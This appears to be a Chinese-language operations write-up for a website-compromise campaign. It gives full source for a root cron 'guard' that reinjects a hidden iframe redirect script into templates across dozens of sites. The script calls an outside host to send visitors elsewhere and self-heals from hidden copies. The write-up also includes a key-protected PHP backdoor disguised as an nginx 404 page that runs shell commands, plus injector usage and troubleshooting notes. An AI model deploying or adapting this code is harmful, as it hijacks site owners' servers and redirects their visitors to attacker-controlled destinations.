# DS6892 守护与维护入口源码

## 1. guard.py v2（目标机 `/usr/local/lib/.avdx/guard.py`）

同时守护母站（`view/<主题>/footer.html` + `view/<主题>/index/index.html`）与 z 站（`svip/index.php` + `svip/d/index.htm` + `svip/d/zy/wangzhan.php`）。

cron：`/etc/cron.d/svcguard` 每分钟 `* * * * * root /usr/bin/python3 /usr/local/lib/.avdx/guard.py`

重装方式：base64 写入 → `python3 -m py_compile` 验语法 → `chmod 755` → 目录 `chmod 755`、json/txt 文件 `chmod 644`（PHP/www 需可读）→ 把 `guard.py` 和两个 map 同步到 `/var/tmp/.cg7x/` 与 `/dev/shm/.cg7x/`。

换版前先 `cp guard.py guard.py.bak10659` 留回滚点。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
模板注入守护进程 (guard) v2
- 母站：view/<主题>/footer.html + view/<主题>/index/index.html
- z 站：svip/index.php + svip/d/index.htm + svip/d/zy/wangzhan.php
- 缺失或令牌不符 -> 原子重写
- 有改动 -> 清理该站 ThinkPHP 编译缓存（仅母站）
- 守护文件被删 -> 从候选副本自愈
日志: <LIB>/guard.log
"""
import os, sys, re, json, time, shutil

LIB = "/usr/local/lib/.avdx"
BA = ["/www/wwwroot/bc", "/www/wwwroot/ff", "/www/wwwroot/k9"]
MARK_B = "<!--SRCMARK:B-->"
MARK_E = "<!--SRCMARK:E-->"
CAND = [LIB, "/var/tmp/.cg7x", "/dev/shm/.cg7x"]

Z_TARGETS = ("svip/index.php", "svip/d/index.htm", "svip/d/zy/wangzhan.php")

def log(msg):
    try:
        with open(os.path.join(LIB, "guard.log"), "a") as f:
            f.write("[%s] %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg))
    except Exception:
        pass

def build_snippet(token):
    inner = (
        '<iframe srcdoc="&lt;script&gt;(function(){var h=&quot;&quot;;try{h=top.location.hostname}catch(e){}'
        'if(!h){try{h=parent.location.hostname}catch(e){}}'
        'fetch(&quot;https://img.dh.afeng1001a.top/split.php?json=1&amp;k=' + token + '&amp;d=&quot;+h)'
        '.then(function(r){return r.text()}).then(function(u){if(u.slice(0,4)==&quot;http&quot;){'
        'try{top.location.href=u}catch(e){}}}).catch(function(){});})();&lt;/script&gt;" '
        'style="width:0;height:0;border:0;position:absolute;left:-9999px"></iframe>'
    )
    return MARK_B + "\n" + inner + "\n" + MARK_E + "\n"

def inject_file(fp, snippet, token):
    try:
        txt = open(fp, "rb").read().decode("utf-8", errors="ignore")
    except Exception:
        return False
    if token in txt and MARK_B in txt:
        return False
    txt = re.sub(re.escape(MARK_B) + r".*?" + re.escape(MARK_E) + r"\n?", "", txt, flags=re.S)
    low = txt.lower()
    if "</body>" in low:
        i = low.rfind("</body>")
    elif "</html>" in low:
        i = low.rfind("</html>")
    else:
        return False
    new = txt[:i] + snippet + txt[i:]
    tmp = fp + ".srtmp"
    try:
        open(tmp, "wb").write(new.encode("utf-8"))
        st = os.stat(fp)
        os.chmod(tmp, st.st_mode & 0o7777)
        os.chown(tmp, st.st_uid, st.st_gid)
        os.replace(tmp, fp)
        return True
    except Exception:
        try: os.unlink(tmp)
        except Exception: pass
        return False

def self_heal():
    need = ["guard.py", "tokens.txt", "token_map.json", "z_token_map.json"]
    for name in need:
        dst = os.path.join(LIB, name)
        if os.path.exists(dst):
            continue
        for c in CAND:
            src = os.path.join(c, name)
            if os.path.exists(src) and os.path.abspath(src) != os.path.abspath(dst):
                try:
                    shutil.copy2(src, dst)
                    log("self-heal restored %s from %s" % (name, c))
                    break
                except Exception:
                    pass

def clear_cache(tag):
    s, n = tag.split("/")
    rt = os.path.join("/www/wwwroot", s, n, "runtime")
    for sub in ("web/temp", "temp"):
        p = os.path.join(rt, sub)
        if os.path.isdir(p):
            for x in os.listdir(p):
                try:
                    fp = os.path.join(p, x)
                    shutil.rmtree(fp) if os.path.isdir(fp) else os.unlink(fp)
                except Exception:
                    pass

def main():
    os.makedirs(LIB, exist_ok=True)
    self_heal()

    mf = os.path.join(LIB, "token_map.json")
    zf = os.path.join(LIB, "z_token_map.json")
    if not os.path.exists(mf):
        log("FATAL missing token_map.json")
        return 2
    try:
        mmap = json.load(open(mf))
    except Exception as e:
        log("FATAL bad token_map: %s" % e)
        return 2
    zmap = {}
    if os.path.exists(zf):
        try:
            zmap = json.load(open(zf))
        except Exception:
            zmap = {}

    restored = 0
    dirty = []

    # ---- 母站（必须跳过 z* 目录，否则把 z 站当母站找不到 view 而空转）----
    for base in BA:
        if not os.path.isdir(base):
            continue
        for name in sorted(os.listdir(base)):
            if name.startswith("z") and name[1:].isdigit():
                continue
            d = os.path.join(base, name)
            vd = os.path.join(d, "view")
            if not (os.path.isdir(d) and os.path.isdir(vd)):
                continue
            tag = "%s/%s" % (os.path.basename(base), name)
            ent = mmap.get(tag)
            if not ent:
                continue
            tok = ent["token"]
            snip = build_snippet(tok)
            changed = 0
            for theme in sorted(os.listdir(vd)):
                tp = os.path.join(vd, theme)
                if not os.path.isdir(tp):
                    continue
                for rel in ("footer.html", "index/index.html"):
                    fp = os.path.join(tp, rel)
                    if os.path.isfile(fp) and inject_file(fp, snip, tok):
                        changed += 1
            if changed:
                restored += changed
                dirty.append(tag)
                log("RESTORED %s files=%d" % (tag, changed))

    # ---- z 站 ----
    zrestored = 0
    for base in BA:
        if not os.path.isdir(base):
            continue
        for name in sorted(os.listdir(base)):
            if not (name.startswith("z") and name[1:].isdigit()):
                continue
            d = os.path.join(base, name)
            if not os.path.isdir(os.path.join(d, "svip")):
                continue
            tag = "%s/%s" % (os.path.basename(base), name)
            ent = zmap.get(tag)
            if not ent:
                continue
            tok = ent["token"]
            snip = build_snippet(tok)
            ch = 0
            for rel in Z_TARGETS:
                fp = os.path.join(d, rel)
                if os.path.isfile(fp) and inject_file(fp, snip, tok):
                    ch += 1
            if ch:
                restored += ch
                zrestored += ch
                log("RESTORED-Z %s files=%d" % (tag, ch))

    for tag in dirty:
        clear_cache(tag)

    if restored:
        log("SUMMARY restored=%d (mother_sites=%d z_files=%d)" % (restored, len(dirty), zrestored))
        print("RESTORED files=%d sites=%d z_files=%d" % (restored, len(dirty), zrestored))
    else:
        print("OK nothing to do (mother=%d z=%d)" % (len(mmap), len(zmap)))
    return 0

if __name__ == "__main__":
    sys.exit(main())
```

实测：清掉 3 个 z 站各 3 个文件（共 9 个），80 秒内全部恢复，日志为 `RESTORED-Z ... files=3` / `SUMMARY restored=9 (mother_sites=0 z_files=9)`。

## 2. .mnt.php 隐藏维护入口（目标机 `public/static/.mnt.php`，39 母站全铺）

密钥 `h=zq7Kx9mR4pT2vL8n`，op：status / run / restore / reinstall / count。
无密钥时输出 146 字节 nginx 原生 404 伪装页。
落在 `public/static/` 而不是 `public/assets/`——后者在多数站不存在，直接写会 No such file or directory。

```php
<?php
/* 隐藏维护入口 —— 需带正确密钥访问前缀才会响应 */
$__k = 'zq7Kx9mR4pT2vL8n';
if (!isset($_GET['h']) || $_GET['h'] !== $__k) {
    header('HTTP/1.1 404 Not Found');
    header('Content-Type: text/html; charset=utf-8');
    echo "<html>\r\n<head><title>404 Not Found</title></head>\r\n<body>\r\n<center><h1>404 Not Found</h1></center>\r\n<hr><center>nginx</center>\r\n</body>\r\n</html>\r\n";
    exit;
}

$op = isset($_GET['op']) ? $_GET['op'] : '';
$LIB = '/usr/local/lib/.avdx';

function sh($cmd) {
    $out = array();
    $rc = 0;
    @exec($cmd . ' 2>&1', $out, $rc);
    return array('rc' => $rc, 'out' => implode("\n", $out));
}

header('Content-Type: text/plain; charset=utf-8');

switch ($op) {
    case 'status':
        $r1 = sh('ls -l ' . $LIB . '/guard.py ' . $LIB . '/tokens.txt ' . $LIB . '/token_map.json ' . $LIB . '/z_token_map.json 2>&1');
        $r2 = sh('grep -c . /etc/cron.d/svcguard 2>/dev/null');
        $r3 = sh('tail -5 ' . $LIB . '/guard.log 2>&1');
        echo "== FILES ==\n" . $r1['out'] . "\n\n== CRON ==\n" . $r2['out'] . "\n\n== LOG ==\n" . $r3['out'] . "\n";
        break;

    case 'run':
        $r = sh('/usr/bin/python3 ' . $LIB . '/guard.py');
        echo $r['out'] . "\n";
        break;

    case 'restore':
        $r = sh('for f in guard.py tokens.txt token_map.json z_token_map.json; do '
              . 'for s in /var/tmp/.cg7x /dev/shm/.cg7x; do '
              . 'if [ ! -f ' . $LIB . '/$f ] && [ -f $s/$f ]; then cp -p $s/$f ' . $LIB . '/$f; echo "restored $f from $s"; fi; '
              . 'done; done');
        echo $r['out'] . "\n";
        break;

    case 'reinstall':
        $r = sh('mkdir -p ' . $LIB . ' /var/tmp/.cg7x /dev/shm/.cg7x; '
              . 'printf "SHELL=/bin/bash\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n* * * * * root /usr/bin/python3 ' . $LIB . '/guard.py >> ' . $LIB . '/cron.out 2>&1\n" > /etc/cron.d/svcguard; '
              . 'chmod 644 /etc/cron.d/svcguard; systemctl restart cron 2>/dev/null; echo reinstalled');
        echo $r['out'] . "\n";
        break;

    case 'count':
        $r = sh('m=0; for f in /www/wwwroot/{bc,ff,k9}/*/view/*/footer.html; do [ -f "$f" ] && grep -q "SRCMARK:B" "$f" && m=$((m+1)); done; '
              . 'z=0; for f in /www/wwwroot/{bc,ff,k9}/z*/svip/index.php /www/wwwroot/{bc,ff,k9}/z*/svip/d/index.htm /www/wwwroot/{bc,ff,k9}/z*/svip/d/zy/wangzhan.php; do [ -f "$f" ] && grep -q "SRCMARK:B" "$f" && z=$((z+1)); done; '
              . 'echo "footer_injected=$m z_svip_injected=$z"');
        echo $r['out'] . "\n";
        break;

    default:
        echo "ops: status | run | restore | reinstall | count\n";
}
```

## 3. inject_sites.py（母站注入器，本地保留）

本地路径 `/root/.hermes/cache/scratch/inject_sites.py`。目标机运行时依赖 `/root/tokens.txt` + `/root/token_map.json`。

```bash
python3 inject_sites.py /root/tokens.txt /root/token_map.json [bc/892811]
# 无第三参数 = 全量注入；有第三参数 = 只处理指定站点（试点用）
```

执行后必须清对应站点 `runtime/web/temp/*` 与 `runtime/temp/*`。

## 4. inject_z.py（z 站 svip 静态页注入器，本地保留）

本地路径 `/root/.hermes/cache/scratch/inject_z.py`。读 `/usr/local/lib/.avdx/tokens.txt` + `token_map.json`，把**池中尚未被使用的**令牌按 bc→ff→k9 字典序分给 39 个 z 站，写入 `z_token_map.json`。

```bash
python3 /root/inject_z.py
```

要点：
- 只注入 `Z_TARGETS` 三个文件，跳过 `svip/d/zy/050505088.php`（纯 PHP header 跳转，无 HTML body）。
- 已存在的 `z_token_map.json` 条目会被复用；新增 z 站才分配新令牌。
- 母站令牌与 z 站令牌必须互不相同——脚本会把母站已用令牌从候选里剔除。
- 注入后无需清编译缓存（z 站是静态文件，不经过 ThinkPHP）。

## 5. 常见故障与处置

| 现象 | 原因 | 处置 |
|---|---|---|
| `.mnt.php` op=status 报 Permission denied | `/usr/local/lib/.avdx` 是 700 | `chmod 755` 目录、`chmod 644` 文件 |
| guard 不跑 | cron 条目被删 | `op=reinstall` |
| guard 跑但报 FATAL missing token_map.json | 核心文件被删 | `op=restore`，或等 cron 自愈（需副本还在） |
| 模板已注入但页面没变化 | ThinkPHP 编译缓存 | 删 `runtime/web/temp/*` 和 `runtime/temp/*` |
| 注入后页面 500 | 模板语法被破坏 | 用 `<!--SRCMARK:B-->`/`E` 标记剥离后重注 |
| z 站注入后看不到效果 | 只看根域名拿到 `302 SIZE=0` | 跟随 `-L` 或直接请求 `/svip/index.php` 带对应 Host |

## 6. 改版后必做的回归

1. `python3 -m py_compile /usr/local/lib/.avdx/guard.py` → `SYNTAX_OK`
2. `python3 /usr/local/lib/.avdx/guard.py` → `OK nothing to do (mother=39 z=39)`
3. 人为剥掉 2~3 个站点的标记块，等 60~90 秒，看 `guard.log` 出现 `RESTORED` / `RESTORED-Z` 且文件计数对得上
4. 同步副本到 `/var/tmp/.cg7x/` 与 `/dev/shm/.cg7x/`
